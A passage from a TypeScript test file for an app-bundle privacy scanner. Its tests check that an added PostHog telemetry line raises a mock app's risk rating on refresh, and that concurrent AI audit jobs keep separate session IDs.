      mainJs: `console.log("initially clean 1");`,
    });
    const app2 = await createMockAppBundle({
      dir: dir2,
      name: "TwinStudio",
      bundleId: "com.example.twinstudio",
      mainJs: `console.log("initially clean 2");`,
    });

    const add1 = await wb.handle({
      method: "POST",
      path: "/scan-custom",
      query: {},
      body: { appPath: app1 },
    });
    const add2 = await wb.handle({
      method: "POST",
      path: "/scan-custom",
      query: {},
      body: { appPath: app2 },
    });

    const rep1Initial = (
      add1.body as { report: { id: string; overallRisk: string } }
    ).report;
    const rep2Initial = (
      add2.body as { report: { id: string; overallRisk: string } }
    ).report;
    expect(rep1Initial.id).not.toBe(rep2Initial.id);
    expect(rep1Initial.overallRisk).toBe("safe");
    expect(rep2Initial.overallRisk).toBe("safe");

    // Modify app1 on disk to add PostHog telemetry WITHOUT calling /scan-custom again
    await writeFile(
      path.join(app1, "Contents/Resources/app/main.js"),
      `posthog.init("phc_live", { api_host: "https://us.i.posthog.com" });\n`,
    );

    // Trigger explicit refresh (GET /scan?refresh=1)
    const refreshRes = await wb.handle({
      method: "GET",
      path: "/scan",
      query: { refresh: "1" },
    });
    const refreshedApps = (
      refreshRes.body as {
        apps: { id: string; appPath: string; overallRisk: string }[];
      }
    ).apps;

    const updated1 = refreshedApps.find((a) => a.appPath === app1)!;
    const updated2 = refreshedApps.find((a) => a.appPath === app2)!;
    expect(updated1.id).toBe(rep1Initial.id);
    expect(updated1.overallRisk).toBe("caution");
    // Twin app2 in dir2 must remain safe and uncontaminated
    expect(updated2.id).toBe(rep2Initial.id);
    expect(updated2.overallRisk).toBe("safe");

    // Now delete app2 from disk and trigger explicit refresh again
    await rm(app2, { recursive: true, force: true });
    const refreshAfterDelete = await wb.handle({
      method: "GET",
      path: "/scan",
      query: { refresh: "1" },
    });
    const appsAfterDelete = (
      refreshAfterDelete.body as {
        apps: { id: string; appPath: string; overallRisk: string }[];
      }
    ).apps;
    const deletedAppReport = appsAfterDelete.find((a) => a.appPath === app2)!;
    expect(deletedAppReport).toBeDefined();
    expect(deletedAppReport.id).toBe(rep2Initial.id);
    expect(deletedAppReport.overallRisk).toBe("error");
  }, 15_000);

  it("TG-20261203-3: preserves both jobs and sessionIds when two different apps trigger concurrent AI audits with interleaved completion", async () => {
    // Session 1 takes 30ms to create, Session 2 takes 5ms to create -> deterministic interleaving
    const wb = openWorkbench({ createSessionDelaysMs: [30, 5] });

    const [resA, resB] = await Promise.all([
      wb.handle({
        method: "POST",
        path: "/ai-audit",
        query: {},
        body: { appId: "ref-case-telemetry", question: "Question for App A" },
      }),
      wb.handle({
        method: "POST",
        path: "/ai-audit",
        query: {},
        body: { appId: "ref-case-codebase", question: "Question for App B" },
      }),
    ]);

    const jobA = (
      resA.body as {
        ok: boolean;
        job: { id: string; appId: string; sessionId: string; status: string };
      }
    ).job;
    const jobB = (
      resB.body as {
        ok: boolean;
        job: { id: string; appId: string; sessionId: string; status: string };
      }
    ).job;

    expect(jobA.id).not.toBe(jobB.id);
    expect(jobA.sessionId).not.toBe(jobB.sessionId);
    expect(jobA.appId).toBe("ref-case-telemetry");
    expect(jobB.appId).toBe("ref-case-codebase");

    // Complete both mock sessions and poll GET /ai-audit
    wb.sessionResults.set(jobA.sessionId, {
      status: "completed",
      text: "Analysis for App A (Telemetry)",
    });
    wb.sessionResults.set(jobB.sessionId, {
      status: "completed",
      text: "Analysis for App B (Codebase)",
    });

    const pollRes = await wb.handle({
      method: "GET",
      path: "/ai-audit",
      query: {},
    });
    const jobs = (
      pollRes.body as {
        ok: boolean;
        jobs: {
          id: string;
          appId: string;
          sessionId: string;
          status: string;
          answer: string;
        }[];
      }
    ).jobs;

    expect(jobs).toHaveLength(2);
    const polledA = jobs.find((j) => j.appId === "ref-case-telemetry")!;
    const polledB = jobs.find((j) => j.appId === "ref-case-codebase")!;
    expect(polledA).toBeDefined();
    expect(polledB).toBeDefined();
    expect(polledA.sessionId).toBe(jobA.sessionId);
    expect(polledA.status).toBe("completed");
    expect(polledA.answer).toBe("Analysis for App A (Telemetry)");
    expect(polledB.sessionId).toBe(jobB.sessionId);
    expect(polledB.status).toBe("completed");
    expect(polledB.answer).toBe("Analysis for App B (Codebase)");
  });
});
